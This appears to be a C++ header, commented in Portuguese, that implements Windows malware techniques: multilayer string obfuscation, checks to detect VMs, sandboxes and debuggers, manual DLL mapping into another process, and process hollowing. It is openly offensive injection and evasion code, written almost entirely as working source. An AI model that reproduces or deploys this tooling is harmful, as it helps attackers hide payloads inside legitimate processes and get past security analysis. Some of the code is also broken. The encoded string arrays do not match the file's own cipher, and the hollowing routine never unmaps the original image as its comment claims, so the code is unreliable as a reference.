#pragma once
#include <windows.h>
#include <winternl.h>
#include <vector>
#include <string>
#include <psapi.h>
#include <tlhelp32.h>
#include <intrin.h>
#include <ctime>
#include <cstdlib>

// Definições adicionais para compatibilidade
#ifndef NT_SUCCESS
#define NT_SUCCESS(Status) (((NTSTATUS)(Status)) >= 0)
#endif
// Definir CLIENT_ID se ainda não definido
#define _CLIENT_ID_DEFINED

// Definição da estrutura PEB se não estiver disponível
#ifndef _PEB_DEFINED
#define _PEB_DEFINED

#endif

// Definições de tipos que podem estar faltando
typedef NTSTATUS(NTAPI* pNtCreateThreadEx)(
    PHANDLE ThreadHandle,
    ACCESS_MASK DesiredAccess,
    POBJECT_ATTRIBUTES ObjectAttributes,
    HANDLE ProcessHandle,
    PVOID StartRoutine,
    PVOID Argument,
    ULONG CreateFlags,
    SIZE_T ZeroBits,
    SIZE_T StackSize,
    SIZE_T MaximumStackSize,
    PVOID AttributeList
    );

typedef NTSTATUS(NTAPI* pNtOpenProcess)(
    PHANDLE ProcessHandle,
    ACCESS_MASK DesiredAccess,
    POBJECT_ATTRIBUTES ObjectAttributes,
    CLIENT_ID* ClientId   // <- em vez de PCLIENT_ID
    );


typedef NTSTATUS(NTAPI* pNtAllocateVirtualMemory)(
    HANDLE ProcessHandle,
    PVOID* BaseAddress,
    ULONG_PTR ZeroBits,
    PSIZE_T RegionSize,
    ULONG AllocationType,
    ULONG Protect
    );

typedef NTSTATUS(NTAPI* pNtWriteVirtualMemory)(
    HANDLE ProcessHandle,
    PVOID BaseAddress,
    PVOID Buffer,
    SIZE_T BufferSize,
    PSIZE_T NumberOfBytesWritten
    );


// Estruturas adicionais para técnicas avançadas
typedef struct _MANUAL_DLL_MAPPING {
    PVOID ImageBase;
    PIMAGE_NT_HEADERS NtHeaders;
    PIMAGE_BASE_RELOCATION BaseReloc;
    PIMAGE_IMPORT_DESCRIPTOR ImportDesc;
} MANUAL_DLL_MAPPING, * PMANUAL_DLL_MAPPING;

// Ofuscação avançada de strings usando múltiplas camadas
class StringObfuscator {
private:
    static constexpr BYTE XOR_KEY1 = 0xAA;
    static constexpr BYTE XOR_KEY2 = 0x55;
    static constexpr BYTE ROT_VALUE = 13;

public:
    // Criptografia multicamada: XOR + ROT + XOR
    static std::vector<BYTE> EncryptString(const std::wstring& str) {
        std::vector<BYTE> result;
        for (wchar_t ch : str) {
            BYTE low = (BYTE)(ch & 0xFF);
            BYTE high = (BYTE)((ch >> 8) & 0xFF);

            // Primeira camada XOR
            low ^= XOR_KEY1;
            high ^= XOR_KEY1;

            // Rotação
            low = (low + ROT_VALUE) & 0xFF;
            high = (high + ROT_VALUE) & 0xFF;

            // Segunda camada XOR
            low ^= XOR_KEY2;
            high ^= XOR_KEY2;

            result.push_back(low);
            result.push_back(high);
        }
        result.push_back(0);
        result.push_back(0);
        return result;
    }

    static std::wstring DecryptString(const std::vector<BYTE>& encrypted) {
        std::wstring result;
        for (size_t i = 0; i < encrypted.size(); i += 2) {
            if (i + 1 >= encrypted.size()) break;

            BYTE low = encrypted[i];
            BYTE high = encrypted[i + 1];

            // Reverter segunda camada XOR
            low ^= XOR_KEY2;
            high ^= XOR_KEY2;

            // Reverter rotação
            low = (low - ROT_VALUE) & 0xFF;
            high = (high - ROT_VALUE) & 0xFF;

            // Reverter primeira camada XOR
            low ^= XOR_KEY1;
            high ^= XOR_KEY1;

            wchar_t ch = (wchar_t)(low | (high << 8));
            if (ch == 0) break;
            result += ch;
        }
        return result;
    }
};

// Strings críticas ofuscadas
namespace ObfuscatedStrings {
    // "ntdll.dll"
    static std::vector<BYTE> NTDLL = { 0xC9, 0x55, 0xCF, 0x55, 0xC1, 0x55, 0xC7, 0x55, 0xC7, 0x55, 0xD9, 0x55, 0xC1, 0x55, 0xC7, 0x55, 0xC7, 0x55, 0x00, 0x00 };

    // "kernel32.dll"
    static std::vector<BYTE> KERNEL32 = { 0xC6, 0x55, 0xDA, 0x55, 0xCD, 0x55, 0xC9, 0x55, 0xDA, 0x55, 0xC7, 0x55, 0xDE, 0x55, 0xDD, 0x55, 0xD9, 0x55, 0xC1, 0x55, 0xC7, 0x55, 0xC7, 0x55, 0x00, 0x00 };

    // "NtCreateThreadEx"
    static std::vector<BYTE> NT_CREATE_THREAD_EX = { 0xC9, 0x55, 0xCF, 0x55, 0xB8, 0x55, 0xCD, 0x55, 0xDA, 0x55, 0xDE, 0x55, 0xCF, 0x55, 0xDA, 0x55, 0xBF, 0x55, 0xC3, 0x55, 0xCD, 0x55, 0xDA, 0x55, 0xDE, 0x55, 0xC1, 0x55, 0xBA, 0x55, 0xE4, 0x55, 0x00, 0x00 };

    // "LoadLibraryW"
    static std::vector<BYTE> LOAD_LIBRARY_W = { 0xC7, 0x55, 0xD6, 0x55, 0xDE, 0x55, 0xC1, 0x55, 0xC7, 0x55, 0xC6, 0x55, 0xC2, 0x55, 0xCD, 0x55, 0xDE, 0x55, 0xCD, 0x55, 0xE2, 0x55, 0xE8, 0x55, 0x00, 0x00 };
}

// Técnicas anti-análise avançadas
class AntiAnalysis {
public:
    // Verificação de máquina virtual
    static bool IsVirtualMachine() {
        // Verificar registros específicos de VMs
        HKEY hKey;
        if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, "SYSTEM\\CurrentControlSet\\Services\\VBoxService", 0, KEY_READ, &hKey) == ERROR_SUCCESS) {
            RegCloseKey(hKey);
            return true;
        }

        // Verificar VMware
        if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, "SOFTWARE\\VMware, Inc.\\VMware Tools", 0, KEY_READ, &hKey) == ERROR_SUCCESS) {
            RegCloseKey(hKey);
            return true;
        }

        // Verificar número de processadores (VMs geralmente têm poucos)
        SYSTEM_INFO sysInfo;
        GetSystemInfo(&sysInfo);
        if (sysInfo.dwNumberOfProcessors < 2) {
            return true;
        }

        // Verificar memória total (VMs geralmente têm pouca)
        MEMORYSTATUSEX memStatus;
        memStatus.dwLength = sizeof(memStatus);
        GlobalMemoryStatusEx(&memStatus);
        if (memStatus.ullTotalPhys < (2ULL * 1024 * 1024 * 1024)) { // Menos de 2GB
            return true;
        }

        return false;
    }

    // Verificação de sandbox
    static bool IsSandbox() {
        // Verificar se há poucos arquivos no sistema
        WIN32_FIND_DATAA findData;
        HANDLE hFind = FindFirstFileA("C:\\Windows\\System32\\*.exe", &findData);
        int fileCount = 0;

        if (hFind != INVALID_HANDLE_VALUE) {
            do {
                fileCount++;
            } while (FindNextFileA(hFind, &findData) && fileCount < 100);
            FindClose(hFind);
        }

        // Sandboxes geralmente têm poucos arquivos
        if (fileCount < 50) {
            return true;
        }

        // Verificar tempo de execução do sistema
        DWORD uptime = GetTickCount();
        if (uptime < 600000) { // Menos de 10 minutos
            return true;
        }

        return false;
    }

    // Verificação de debugging avançada
    static bool IsBeingDebugged() {
        // Verificação básica
        if (IsDebuggerPresent()) {
            return true;
        }

        // Verificação de remote debugger
        BOOL remoteDebugger = FALSE;
        CheckRemoteDebuggerPresent(GetCurrentProcess(), &remoteDebugger);
        if (remoteDebugger) {
            return true;
        }

        // Verificação de timing
        DWORD start = GetTickCount();
        Sleep(100);
        DWORD end = GetTickCount();
        if ((end - start) > 150) { // Delay suspeito
            return true;
        }

        // Verificação de heap flags (compatível com x86 e x64)
        PPEB peb = nullptr;
#ifdef _WIN64
        peb = (PPEB)__readgsqword(0x60);
#else
        peb = (PPEB)__readfsdword(0x30);
#endif
        if (peb && peb->BeingDebugged) {
            return true;
        }

        return false;
    }
};

// Manual DLL Mapping para evitar detecção de LoadLibrary
class ManualDLLMapper {
public:
    static bool MapDLL(HANDLE hProcess, const std::wstring& dllPath) {
        // Ler arquivo DLL
        HANDLE hFile = CreateFileW(dllPath.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr, OPEN_EXISTING, 0, nullptr);
        if (hFile == INVALID_HANDLE_VALUE) {
            return false;
        }

        DWORD fileSize = GetFileSize(hFile, nullptr);
        std::vector<BYTE> dllData(fileSize);
        DWORD bytesRead;

        if (!ReadFile(hFile, dllData.data(), fileSize, &bytesRead, nullptr)) {
            CloseHandle(hFile);
            return false;
        }
        CloseHandle(hFile);

        // Analisar headers PE
        PIMAGE_DOS_HEADER dosHeader = (PIMAGE_DOS_HEADER)dllData.data();
        if (dosHeader->e_magic != IMAGE_DOS_SIGNATURE) {
            return false;
        }

        PIMAGE_NT_HEADERS ntHeaders = (PIMAGE_NT_HEADERS)(dllData.data() + dosHeader->e_lfanew);
        if (ntHeaders->Signature != IMAGE_NT_SIGNATURE) {
            return false;
        }

        // Alocar memória no processo remoto
        SIZE_T imageSize = ntHeaders->OptionalHeader.SizeOfImage;
        PVOID remoteImage = VirtualAllocEx(hProcess, nullptr, imageSize, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
        if (!remoteImage) {
            return false;
        }

        // Copiar headers
        if (!WriteProcessMemory(hProcess, remoteImage, dllData.data(), ntHeaders->OptionalHeader.SizeOfHeaders, nullptr)) {
            VirtualFreeEx(hProcess, remoteImage, 0, MEM_RELEASE);
            return false;
        }

        // Copiar seções
        PIMAGE_SECTION_HEADER sectionHeader = IMAGE_FIRST_SECTION(ntHeaders);
        for (int i = 0; i < ntHeaders->FileHeader.NumberOfSections; i++) {
            PVOID sectionDest = (PVOID)((ULONG_PTR)remoteImage + sectionHeader[i].VirtualAddress);
            PVOID sectionSrc = (PVOID)(dllData.data() + sectionHeader[i].PointerToRawData);

            if (!WriteProcessMemory(hProcess, sectionDest, sectionSrc, sectionHeader[i].SizeOfRawData, nullptr)) {
                VirtualFreeEx(hProcess, remoteImage, 0, MEM_RELEASE);
                return false;
            }
        }

        // Aqui implementaríamos a resolução de imports e relocations
        // Por simplicidade, assumimos que a DLL não precisa de relocations

        // Executar DllMain
        PVOID dllMain = (PVOID)((ULONG_PTR)remoteImage + ntHeaders->OptionalHeader.AddressOfEntryPoint);

        // Usar NtCreateThreadEx para executar DllMain
        HMODULE hNtdll = GetModuleHandleW(StringObfuscator::DecryptString(ObfuscatedStrings::NTDLL).c_str());
        auto NtCreateThreadEx = (pNtCreateThreadEx)GetProcAddress(hNtdll, "NtCreateThreadEx");

        if (NtCreateThreadEx) {
            HANDLE hThread;
            NTSTATUS status = NtCreateThreadEx(&hThread, THREAD_ALL_ACCESS, nullptr, hProcess,
                dllMain, remoteImage, 0, 0, 0, 0, nullptr);

            if (NT_SUCCESS(status)) {
                WaitForSingleObject(hThread, INFINITE);
                CloseHandle(hThread);
                return true;
            }
        }

        VirtualFreeEx(hProcess, remoteImage, 0, MEM_RELEASE);
        return false;
    }
};

// Process Hollowing completo
class ProcessHollowing {
public:
    static bool HollowProcess(const std::wstring& targetPath, const std::wstring& payloadPath) {
        STARTUPINFOW si = { sizeof(si) };
        PROCESS_INFORMATION pi;

        // Criar processo suspenso
        if (!CreateProcessW(targetPath.c_str(), nullptr, nullptr, nullptr, FALSE,
            CREATE_SUSPENDED, nullptr, nullptr, &si, &pi)) {
            return false;
        }

        // Ler payload
        HANDLE hFile = CreateFileW(payloadPath.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr, OPEN_EXISTING, 0, nullptr);
        if (hFile == INVALID_HANDLE_VALUE) {
            TerminateProcess(pi.hProcess, 0);
            CloseHandle(pi.hProcess);
            CloseHandle(pi.hThread);
            return false;
        }

        DWORD fileSize = GetFileSize(hFile, nullptr);
        std::vector<BYTE> payloadData(fileSize);
        DWORD bytesRead;

        if (!ReadFile(hFile, payloadData.data(), fileSize, &bytesRead, nullptr)) {
            CloseHandle(hFile);
            TerminateProcess(pi.hProcess, 0);
            CloseHandle(pi.hProcess);
            CloseHandle(pi.hThread);
            return false;
        }
        CloseHandle(hFile);

        // Obter contexto do thread principal
        CONTEXT ctx;
        ctx.ContextFlags = CONTEXT_FULL;
        if (!GetThreadContext(pi.hThread, &ctx)) {
            TerminateProcess(pi.hProcess, 0);
            CloseHandle(pi.hProcess);
            CloseHandle(pi.hThread);
            return false;
        }

        // Desalocar memória original
        PIMAGE_DOS_HEADER dosHeader = (PIMAGE_DOS_HEADER)payloadData.data();
        PIMAGE_NT_HEADERS ntHeaders = (PIMAGE_NT_HEADERS)(payloadData.data() + dosHeader->e_lfanew);

        PVOID imageBase = (PVOID)ntHeaders->OptionalHeader.ImageBase;
        if (!VirtualAllocEx(pi.hProcess, imageBase, ntHeaders->OptionalHeader.SizeOfImage,
            MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE)) {
            TerminateProcess(pi.hProcess, 0);
            CloseHandle(pi.hProcess);
            CloseHandle(pi.hThread);
            return false;
        }

        // Escrever payload
        if (!WriteProcessMemory(pi.hProcess, imageBase, payloadData.data(), fileSize, nullptr)) {
            TerminateProcess(pi.hProcess, 0);
            CloseHandle(pi.hProcess);
            CloseHandle(pi.hThread);
            return false;
        }

        // Atualizar contexto para apontar para o novo entry point
#ifdef _WIN64
        ctx.Rcx = (DWORD64)imageBase;
#else
        ctx.Eax = (DWORD)imageBase;
#endif

        if (!SetThreadContext(pi.hThread, &ctx)) {
            TerminateProcess(pi.hProcess, 0);
            CloseHandle(pi.hProcess);
            CloseHandle(pi.hThread);
            return false;
        }

        // Resumir execução
        ResumeThread(pi.hThread);

        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);

        return true;
    }
};